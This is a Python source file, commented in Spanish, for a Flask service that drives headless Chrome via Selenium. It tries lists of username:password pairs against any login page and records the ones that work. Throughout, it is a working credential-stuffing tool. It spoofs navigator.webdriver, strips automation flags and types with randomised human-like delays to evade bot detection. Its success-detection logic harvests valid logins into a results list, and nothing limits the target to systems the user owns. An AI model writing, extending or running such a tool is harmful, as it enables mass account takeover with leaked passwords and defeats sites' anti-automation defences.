from flask import Flask, request, jsonify, send_from_directory
from flask_cors import CORS
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from selenium.common.exceptions import TimeoutException, WebDriverException
import time
import random
import os
import shutil
from datetime import datetime
import threading
from urllib.parse import urlparse, parse_qs

app = Flask(__name__, static_folder='.')
CORS(app)

# ============================
#   MANEJO POR SESSION_ID
# ============================

def create_empty_state():
    return {
        'running': False,
        'progress': 0,
        'total': 0,
        'current': '',
        'logs': [],
        'results': {
            'success': 0, 
            'failed': 0, 
            'valid_credentials': [],
            'failed_credentials': []  # NUEVA LISTA PARA GUARDAR FALLIDAS
        }
    }

sessions = {}
sessions_lock = threading.Lock()


def get_session(sid):
    with sessions_lock:
        if sid not in sessions:
            sessions[sid] = {
                'state': create_empty_state(),
                'thread': None,
                'tester': None,
            }
        return sessions[sid]


def get_state(sid):
    return get_session(sid)['state']


def add_log(sid, message, log_type='info'):
    state = get_state(sid)
    timestamp = datetime.now().strftime("%H:%M:%S")
    state['logs'].append({
        'time': timestamp,
        'message': message,
        'type': log_type
    })
    if len(state['logs']) > 200:
        state['logs'].pop(0)
    print(f"[{sid}] [{timestamp}] [{log_type.upper()}] {message}")


# ============================
#   CLASE SELENIUM
# ============================

class SeleniumTester:
    def __init__(self, sid, target_url, headless=True):
        self.sid = sid
        self.driver = None
        self.target_url = target_url
        self.headless = headless
        self.initial_url = None
        self.initial_path = None

    def setup_driver(self):
        add_log(self.sid, "Iniciando navegador Chrome...", "info")

        options = Options()
        if self.headless:
            options.add_argument('--headless=new')

        options.add_argument('--no-sandbox')
        options.add_argument('--disable-dev-shm-usage')
        options.add_argument('--disable-gpu')
        options.add_argument('--disable-software-rasterizer')
        options.add_argument('--window-size=1920,1080')
        options.add_argument('--disable-blink-features=AutomationControlled')
        options.add_argument('--user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
        options.add_argument('--disable-extensions')
        options.add_argument('--disable-setuid-sandbox')
        options.add_argument('--disable-background-timer-throttling')
        options.add_argument('--disable-backgrounding-occluded-windows')
        options.add_argument('--disable-renderer-backgrounding')
        options.add_argument('--disable-hang-monitor')
        options.add_argument('--disable-ipc-flooding-protection')

        options.add_experimental_option("excludeSwitches", ["enable-automation"])
        options.add_experimental_option('useAutomationExtension', False)

        try:
            chromedriver_path = shutil.which('chromedriver') or '/usr/local/bin/chromedriver'

            if not os.path.exists(chromedriver_path):
                add_log(self.sid, f"❌ ChromeDriver no encontrado: {chromedriver_path}", "error")
                return False

            add_log(self.sid, f"ChromeDriver: {chromedriver_path}", "info")
            service = Service(executable_path=chromedriver_path)

            self.driver = webdriver.Chrome(service=service, options=options)
            self.driver.set_page_load_timeout(90)
            self.driver.set_script_timeout(90)
            self.driver.implicitly_wait(15)

            try:
                self.driver.execute_cdp_cmd('Page.addScriptToEvaluateOnNewDocument', {
                    'source': '''
                        Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                        Object.defineProperty(navigator, 'plugins', {get: () => [1, 2, 3, 4, 5]});
                    '''
                })
            except Exception:
                pass

            add_log(self.sid, "✅ Navegador iniciado", "success")
            return True

        except WebDriverException as e:
            add_log(self.sid, f"❌ Error WebDriver: {str(e)[:200]}", "error")
            return False
        except Exception as e:
            add_log(self.sid, f"❌ Error: {str(e)[:200]}", "error")
            return False

    def wait_for_page_load(self, timeout=45):
        try:
            add_log(self.sid, "Esperando carga...", "info")
            WebDriverWait(self.driver, timeout).until(
                lambda d: d.execute_script("return document.readyState") == "complete"
            )
            WebDriverWait(self.driver, 20).until(
                EC.presence_of_element_located((By.TAG_NAME, "input"))
            )
            time.sleep(4)
            add_log(self.sid, "✔ Página cargada", "success")
            return True
        except TimeoutException:
            add_log(self.sid, "⚠ Timeout carga", "error")
            return False
        except Exception as e:
            add_log(self.sid, f"⚠ Error espera carga: {e}", "error")
            return False

    def find_login_fields(self):
        add_log(self.sid, "Buscando campos...", "info")

        if not self.wait_for_page_load():
            return None, None

        username_field = None
        password_field = None

        try:
            # PASSWORD
            password_selectors = [
                "input[type='password']",
                "input[name*='password' i]",
                "input[id*='password' i]",
                "input[placeholder*='contraseña' i]",
                "input[placeholder*='password' i]"
            ]
            for selector in password_selectors:
                try:
                    elements = self.driver.find_elements(By.CSS_SELECTOR, selector)
                    for elem in elements:
                        if elem.is_displayed() and elem.is_enabled():
                            password_field = elem
                            add_log(self.sid, f"✔ Password: {selector}", "success")
                            break
                    if password_field:
                        break
                except Exception:
                    continue

            if not password_field:
                add_log(self.sid, "❌ No hay campo password", "error")
                return None, None

            # USERNAME
            username_selectors = [
                "input[type='email']",
                "input[type='text']",
                "input[name*='email' i]",
                "input[name*='usuario' i]",
                "input[name*='user' i]",
                "input[id*='email' i]",
                "input[placeholder*='email' i]",
                "input[placeholder*='usuario' i]",
                "input[placeholder*='celular' i]"
            ]
            for selector in username_selectors:
                try:
                    elements = self.driver.find_elements(By.CSS_SELECTOR, selector)
                    for elem in elements:
                        if (elem.is_displayed() and
                            elem.is_enabled() and
                            elem != password_field):
                            username_field = elem
                            add_log(self.sid, f"✔ Username: {selector}", "success")
                            break
                    if username_field:
                        break
                except Exception:
                    continue

            # FALLBACK
            if not username_field:
                try:
                    all_inputs = self.driver.find_elements(By.TAG_NAME, "input")
                    for inp in all_inputs:
                        inp_type = (inp.get_attribute("type") or "text").lower()
                        if (inp.is_displayed() and
                            inp.is_enabled() and
                            inp_type not in ['password', 'hidden', 'submit', 'button', 'checkbox', 'radio'] and
                            inp != password_field):
                            username_field = inp
                            add_log(self.sid, "✔ Username (fallback)", "success")
                            break
                except Exception:
                    pass

            if username_field and password_field:
                add_log(self.sid, "✅ CAMPOS ENCONTRADOS", "success")
                return username_field, password_field
            else:
                add_log(self.sid, "❌ Falta username", "error")
                return None, None

        except Exception as e:
            add_log(self.sid, f"❌ Error find_login_fields: {str(e)[:100]}", "error")
            return None, None

    def fill_and_submit(self, username_field, password_field, username, password):
        try:
            add_log(self.sid, f"Llenando: {username[:15]}...", "info")

            # Username
            self.driver.execute_script("arguments[0].scrollIntoView(true);", username_field)
            time.sleep(0.5)
            username_field.click()
            time.sleep(0.3)
            username_field.clear()
            time.sleep(0.5)

            for char in username:
                username_field.send_keys(char)
                time.sleep(random.uniform(0.05, 0.12))

            time.sleep(0.8)

            # Password
            password_field.click()
            time.sleep(0.3)
            password_field.clear()
            time.sleep(0.5)

            for char in password:
                password_field.send_keys(char)
                time.sleep(random.uniform(0.05, 0.12))

            time.sleep(1)

            # Botón submit
            submit_selectors = [
                "//button[contains(translate(., 'ABCDEFGHIJKLMNOPQRSTUVWXYZ', 'abcdefghijklmnopqrstuvwxyz'), 'iniciar')]",
                "//button[contains(translate(., 'ABCDEFGHIJKLMNOPQRSTUVWXYZ', 'abcdefghijklmnopqrstuvwxyz'), 'login')]",
                "//button[contains(translate(., 'ABCDEFGHIJKLMNOPQRSTUVWXYZ', 'abcdefghijklmnopqrstuvwxyz'), 'entrar')]",
                "//button[@type='submit']",
                "//input[@type='submit']",
                "//button[contains(@class,'btn-primary')]",
                "//button[contains(@class,'submit')]",
                "//form//button[1]"
            ]

            submitted = False
            for selector in submit_selectors:
                try:
                    button = WebDriverWait(self.driver, 3).until(
                        EC.element_to_be_clickable((By.XPATH, selector))
                    )
                    self.driver.execute_script("arguments[0].scrollIntoView(true);", button)
                    time.sleep(0.3)
                    try:
                        button.click()
                    except Exception:
                        self.driver.execute_script("arguments[0].click();", button)
                    add_log(self.sid, "✔ Click submit", "info")
                    submitted = True
                    break
                except Exception:
                    continue

            if not submitted:
                password_field.send_keys("\n")
                add_log(self.sid, "✔ Enter submit", "info")

            return True

        except Exception as e:
            add_log(self.sid, f"❌ Error llenando: {str(e)[:100]}", "error")
            return False

    def check_success(self):
        """
        Retorna una tupla: (success: bool, reason: str)
        """
        add_log(self.sid, "Esperando respuesta del servidor...", "info")
        time.sleep(10)

        try:
            try:
                _ = self.driver.title
            except WebDriverException:
                add_log(self.sid, "❌ Navegador cerrado prematuramente", "error")
                return False, "Navegador cerrado"

            current_url = self.driver.current_url
            page_source = self.driver.page_source.lower()
            page_title = self.driver.title.lower()

            initial_parsed = urlparse(self.initial_url) if self.initial_url else None
            current_parsed = urlparse(current_url)

            add_log(self.sid, f"URL inicial: {self.initial_url}", "info")
            add_log(self.sid, f"URL actual: {current_url}", "info")

            # 1. ERRORES EXPLÍCITOS
            error_mapping = {
                "email o número de celular válido": "Email o número inválido",
                "contraseña debe tener": "Contraseña no cumple requisitos",
                "credenciales incorrectas": "Credenciales incorrectas",
                "usuario no existe": "Usuario no existe",
                "contraseña incorrecta": "Contraseña incorrecta",
                "invalid credentials": "Credenciales inválidas",
                "wrong password": "Contraseña incorrecta",
                "incorrect username": "Usuario incorrecto",
                "incorrect password": "Contraseña incorrecta",
                "authentication failed": "Autenticación fallida",
                "login failed": "Login fallido",
                "invalid login": "Login inválido",
                "invalid email": "Email inválido",
                "usuario o contraseña": "Usuario o contraseña incorrectos",
                "user or password": "Usuario o contraseña incorrectos"
            }
            
            for keyword, reason in error_mapping.items():
                if keyword in page_source:
                    add_log(self.sid, f"❌ ERROR: '{keyword}'", "error")
                    return False, reason

            # 2. ELEMENTOS DE ERROR EN DOM
            try:
                error_elements = self.driver.find_elements(
                    By.XPATH,
                    "//*[contains(@class,'error') or contains(@class,'alert-danger') or "
                    "contains(@class,'invalid') or contains(@class,'warning')]"
                )
                for elem in error_elements:
                    if elem.is_displayed():
                        error_text = elem.text.strip()
                        if len(error_text) > 5:
                            add_log(self.sid, f"❌ Error DOM: {error_text[:60]}", "error")
                            return False, f"Error: {error_text[:60]}"
            except Exception:
                pass

            # 3. PARÁMETROS ERROR EN URL
            if current_parsed.query:
                query_params = parse_qs(current_parsed.query)
                error_params = ['error', 'failed', 'invalid', 'incorrect']
                for param in error_params:
                    if param in query_params:
                        add_log(self.sid, f"❌ Parámetro error en URL: {param}", "error")
                        return False, f"Error en URL: {param}"

            # 4. CAMPOS LOGIN TODAVÍA PRESENTES
            try:
                password_fields = self.driver.find_elements(By.CSS_SELECTOR, "input[type='password']")
                visible_passwords = [pf for pf in password_fields if pf.is_displayed()]
                if visible_passwords:
                    login_buttons = self.driver.find_elements(
                        By.XPATH,
                        "//button[contains(translate(.,'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'iniciar') or "
                        "contains(translate(.,'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'login')]"
                    )
                    if any(btn.is_displayed() for btn in login_buttons):
                        add_log(self.sid, "❌ Formulario login aún visible", "error")
                        return False, "Formulario login aún visible"
            except Exception:
                pass

            # 5. CAMBIO DE URL
            url_changed_positively = False
            if initial_parsed and current_parsed:
                initial_path = initial_parsed.path.rstrip('/')
                current_path = current_parsed.path.rstrip('/')
                if current_path != initial_path:
                    forbidden_paths = ['login', 'signin', 'error', 'auth', 'authenticate']
                    if not any(fp in current_path.lower() for fp in forbidden_paths):
                        url_changed_positively = True
                        add_log(self.sid, f"✔ URL cambió: {initial_path} → {current_path}", "info")

            # 6. PALABRAS CLAVE DE ÉXITO
            success_keywords = [
                "dashboard", "bienvenido", "welcome", "logout",
                "cerrar sesión", "sign out", "perfil", "profile",
                "configuración", "settings", "account", "cuenta",
                "mi cuenta", "my account", "home", "inicio"
            ]
            success_count = sum(1 for kw in success_keywords if kw in page_source)

            title_success = any(kw in page_title for kw in ['dashboard', 'home', 'inicio', 'perfil'])
            if title_success and 'login' not in page_title:
                success_count += 2

            add_log(self.sid, f"Score éxito: {success_count}, URL cambió: {url_changed_positively}", "info")

            # DECISIÓN FINAL
            if success_count >= 3 and url_changed_positively:
                add_log(self.sid, f"✅ LOGIN EXITOSO (fuerte: score={success_count}, URL+)", "success")
                return True, "Login exitoso"

            if success_count >= 5:
                add_log(self.sid, f"✅ LOGIN EXITOSO (SPA: score={success_count})", "success")
                return True, "Login exitoso"

            if url_changed_positively and success_count >= 2:
                add_log(self.sid, f"✅ LOGIN EXITOSO (score={success_count}, URL+)", "success")
                return True, "Login exitoso"

            add_log(self.sid, f"❌ Login fallido (score={success_count}, URL={url_changed_positively})", "error")
            return False, "Login fallido - credenciales incorrectas"

        except WebDriverException as e:
            add_log(self.sid, f"❌ Error WebDriver en verificación: {str(e)[:100]}", "error")
            return False, "Error de conexión"
        except Exception as e:
            add_log(self.sid, f"❌ Error verificando: {str(e)[:150]}", "error")
            return False, f"Error: {str(e)[:50]}"

    def test_credential(self, username, password):
        max_retries = 2
        sid = self.sid
        state = get_state(sid)

        for attempt in range(max_retries):
            if not state['running']:
                add_log(sid, "⏹ Detenido antes de probar credencial", "info")
                return False, "Test detenido"

            try:
                if attempt > 0:
                    add_log(sid, f"Reintento {attempt + 1}/{max_retries}", "info")
                    time.sleep(3)

                add_log(sid, f"→ Probando: {username}", "info")

                self.driver.get(self.target_url)
                time.sleep(5)

                self.initial_url = self.driver.current_url
                self.initial_path = urlparse(self.initial_url).path
                add_log(sid, f"URL base guardada: {self.initial_url}", "info")

                user_field, pass_field = self.find_login_fields()
                if not user_field or not pass_field:
                    add_log(sid, "⚠ Campos no encontrados", "error")
                    if attempt < max_retries - 1:
                        continue
                    return False, "Campos de login no encontrados"

                if not self.fill_and_submit(user_field, pass_field, username, password):
                    if attempt < max_retries - 1:
                        continue
                    return False, "Error al llenar formulario"

                success, reason = self.check_success()
                if success:
                    add_log(sid, f"🎯 VÁLIDA: {username}:{password}", "success")
                return success, reason

            except WebDriverException as e:
                add_log(sid, f"❌ Error WebDriver: {str(e)[:100]}", "error")
                if attempt < max_retries - 1:
                    add_log(sid, "Reintentando...", "info")
                    time.sleep(5)
                    continue
                return False, "Error de conexión WebDriver"
            except Exception as e:
                add_log(sid, f"❌ Error: {str(e)[:150]}", "error")
                if attempt < max_retries - 1:
                    continue
                return False, f"Error: {str(e)[:50]}"

        return False, "Máximo de reintentos alcanzado"

    def cleanup(self):
        try:
            if self.driver:
                self.driver.quit()
                add_log(self.sid, "Navegador cerrado", "info")
        except Exception as e:
            add_log(self.sid, f"⚠ Error cerrando navegador: {e}", "error")


# ============================
#   HILO DE TEST POR SESIÓN
# ============================

def run_test_thread(sid, target_url, credentials):
    session = get_session(sid)
    state = session['state']

    state['running'] = True
    state['progress'] = 0
    state['total'] = len(credentials)
    state['logs'] = []
    state['results'] = {
        'success': 0, 
        'failed': 0, 
        'valid_credentials': [],
        'failed_credentials': []
    }

    tester = SeleniumTester(sid, target_url, headless=True)
    session['tester'] = tester

    if not tester.setup_driver():
        state['running'] = False
        session['tester'] = None
        add_log(sid, "❌ No se pudo iniciar navegador", "error")
        return

    try:
        for i, (username, password) in enumerate(credentials):
            if not state['running']:
                add_log(sid, "⏹ Test detenido desde fuera", "info")
                break

            state['current'] = f"{username}:****"
            state['progress'] = i + 1

            success, reason = tester.test_credential(username, password)
            
            if success:
                state['results']['success'] += 1
                state['results']['valid_credentials'].append({
                    'username': username,
                    'password': password
                })
                time.sleep(10)
            else:
                state['results']['failed'] += 1
                state['results']['failed_credentials'].append({
                    'username': username,
                    'password': password,
                    'reason': reason  # AQUÍ GUARDAMOS LA RAZÓN DEL FALLO
                })
                time.sleep(random.uniform(4, 6))

    except Exception as e:
        add_log(sid, f"❌ Error fatal: {str(e)[:200]}", "error")
    finally:
        tester.cleanup()
        session['tester'] = None
        state['running'] = False
        state['current'] = ''
        add_log(sid, "✔ Test finalizado", "info")


# ============================
#   RUTAS FLASK
# ============================

@app.route('/')
def index():
    return send_from_directory('.', 'index.html')


@app.route('/api/start', methods=['POST'])
def start_test():
    data = request.json or {}

    sid = data.get('session_id') or request.args.get('session_id') or 'default'
    target_url = data.get('target_url', '').strip()
    credentials_text = data.get('credentials', '').strip()

    if not target_url:
        return jsonify({'error': 'URL requerida'}), 400

    credentials = []
    for line in credentials_text.splitlines():
        line = line.strip()
        if line and ':' in line and not line.startswith('#'):
            user, pwd = line.split(':', 1)
            user = user.strip()
            pwd = pwd.strip()
            if user and pwd:
                credentials.append((user, pwd))

    if not credentials:
        return jsonify({'error': 'No hay credenciales válidas'}), 400

    session = get_session(sid)
    state = session['state']
    thread = session['thread']
    tester = session['tester']

    if thread is not None and thread.is_alive():
        add_log(sid, "⚠ Deteniendo test anterior para iniciar uno nuevo", "info")
        state['running'] = False
        if tester is not None:
            tester.cleanup()
            session['tester'] = None
        thread.join(timeout=15)

    session['state'] = create_empty_state()
    state = session['state']
    state['total'] = len(credentials)

    new_thread = threading.Thread(target=run_test_thread, args=(sid, target_url, credentials))
    new_thread.daemon = False
    session['thread'] = new_thread
    new_thread.start()

    return jsonify({'message': 'Test iniciado', 'total': len(credentials), 'session_id': sid})


@app.route('/api/stop', methods=['POST'])
def stop_test():
    data = request.json or {}
    sid = data.get('session_id') or request.args.get('session_id') or 'default'

    session = get_session(sid)
    state = session['state']
    thread = session['thread']
    tester = session['tester']

    add_log(sid, "⏹ /api/stop llamado", "info")
    state['running'] = False

    if tester is not None:
        tester.cleanup()
        session['tester'] = None

    if thread is not None and thread.is_alive():
        add_log(sid, "⚠ Esperando que termine el hilo actual", "info")
        thread.join(timeout=15)

    return jsonify({'message': 'Test detenido', 'session_id': sid})


@app.route('/api/status', methods=['GET'])
def get_status():
    sid = request.args.get('session_id') or request.args.get('sid') or 'default'
    state = get_state(sid)
    return jsonify(state)


@app.route('/api/clear', methods=['POST'])
def clear_logs():
    data = request.json or {}
    sid = data.get('session_id') or request.args.get('session_id') or 'default'
    state = get_state(sid)
    state['logs'] = []
    state['results'] = {
        'success': 0, 
        'failed': 0, 
        'valid_credentials': [],
        'failed_credentials': []
    }
    return jsonify({'message': 'Logs limpiados', 'session_id': sid})


if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    app.run(host='0.0.0.0', port=port, debug=False)